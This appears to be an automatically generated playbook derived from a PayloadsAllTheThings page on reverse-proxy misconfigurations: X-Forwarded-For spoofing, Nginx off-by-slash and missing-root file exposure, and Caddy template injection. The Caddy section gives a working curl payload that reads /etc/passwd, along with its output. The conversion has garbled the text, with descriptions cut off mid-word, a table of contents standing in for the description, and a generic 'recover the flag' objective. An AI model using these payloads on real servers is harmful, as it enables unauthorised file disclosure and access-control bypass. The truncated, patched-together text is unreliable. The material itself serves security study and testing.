# Reverse Proxy Misconfigurations

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D4A2E185EB86E4C`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Reverse Proxy Misconfigurations/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Reverse%20Proxy%20Misconfigurations/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology HTTP Headers X-Forwarded-For X-Real-IP True-Client-IP Nginx Off By Slash Missing Root Location Caddy Template Injection Labs References

## Concept

Tools Methodology HTTP Headers X-Forwarded-For X-Real-IP True-Client-IP Nginx Off By Slash Missing Root Location Caddy Template Injection Labs References

## Objective

Reproduce the documented solution for Reverse Proxy Misconfigurations and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- X-Forwarded-For
- X-Forwarded-For (command 2)
- Off By Slash
- Off By Slash (command 2)

## Tools

curl, python, file

## Phases

### analysis: X-Forwarded-For

X-Forwarded-For is an HTTP header used to identify the originating IP address of a client connecting to a web server through an HTTP proxy or a load balancer. When a client makes a request through a proxy or load balancer, that proxy adds an X-Forwarded-For header containing the client’s real IP address. If there are multiple proxies (a request passes through several), each proxy adds the address from which it received the request to the header, comma-separated. Nginx can override the header wit

```bash
X-Forwarded-For: {target_ip}, {target_ip}, {target_ip}
```

### analysis: X-Forwarded-For (command 2)

X-Forwarded-For is an HTTP header used to identify the originating IP address of a client connecting to a web server through an HTTP proxy or a load balancer. When a client makes a request through a proxy or load balancer, that proxy adds an X-Forwarded-For header containing the client’s real IP address. If there are multiple proxies (a request passes through several), each proxy adds the address from which it received the request to the header, comma-separated. Nginx can override the header wit

```bash
proxy_set_header X-Forwarded-For $remote_addr;
```

### analysis: Off By Slash

Nginx matches incoming request URIs against the location blocks defined in your configuration. location /app/ matches requests to /app/, /app/foo, /app/bar/123, etc. location /app (no trailing slash) matches /app* (i.e., /application, /appfile, etc.), This means in Nginx, the presence or absence of a slash in a location block changes the matching logic. Example of a vulnerable configuration: An attacker requesting /styles../secret.txt resolves to /path/styles/../secret.txt

```bash
server {
  location /app/ {
    # Handles /app/ and anything below, e.g., /app/foo
  }
  location /app {
    # Handles only /app with nothing after OR routes like /application, /appzzz
  }
}
```

### analysis: Off By Slash (command 2)

Nginx matches incoming request URIs against the location blocks defined in your configuration. location /app/ matches requests to /app/, /app/foo, /app/bar/123, etc. location /app (no trailing slash) matches /app* (i.e., /application, /appfile, etc.), This means in Nginx, the presence or absence of a slash in a location block changes the matching logic. Example of a vulnerable configuration: An attacker requesting /styles../secret.txt resolves to /path/styles/../secret.txt

```bash
location /styles {
  alias /path/css/;
}
```

### analysis: Missing Root Location

The root /etc/nginx; directive sets the server's root directory for static files. The configuration doesn't have a root location /, it will be set globally set. A request to /nginx.conf would resolve to /etc/nginx/nginx.conf.

```bash
server {
  root /etc/nginx;

  location /hello.txt {
    try_files $uri $uri/ =404;
    proxy_pass http://127.0.0.1:8080/;
  }
}
```

### exploitation: Template Injection

The provided Caddy web server config uses the templates directive, which allows dynamic content rendering with Go templates. This tells Caddy to process the response string as a template, and interpolate any variables (using Go template syntax) present in the referenced request header. In this curl request, the attacker supplied as Referer header a Go template expression: {{readFile "etc/passwd"}}. Because Caddy is running the templates directive, it will evaluate anything in curly braces inside

```bash
:80 {
    root * /
    templates
    respond "You came from {http.request.header.Referer}"
}
```

**Expected:** HTTP/1.1 200 OK
Content-Length: 716
Content-Type: text/plain; charset=utf-8
Server: Caddy
Date: Thu, 24 Jul 2025 08:00:50 GMT

You came from root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin

### exploitation: Template Injection (command 2)

The provided Caddy web server config uses the templates directive, which allows dynamic content rendering with Go templates. This tells Caddy to process the response string as a template, and interpolate any variables (using Go template syntax) present in the referenced request header. In this curl request, the attacker supplied as Referer header a Go template expression: {{readFile "etc/passwd"}}. Because Caddy is running the templates directive, it will evaluate anything in curly braces inside

```bash
curl -H 'Referer: {{readFile "etc/passwd"}}' http://localhost/
```

**Expected:** HTTP/1.1 200 OK
Content-Length: 716
Content-Type: text/plain; charset=utf-8
Server: Caddy
Date: Thu, 24 Jul 2025 08:00:50 GMT

You came from root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Reverse Proxy Misconfigurations/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Reverse%20Proxy%20Misconfigurations/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
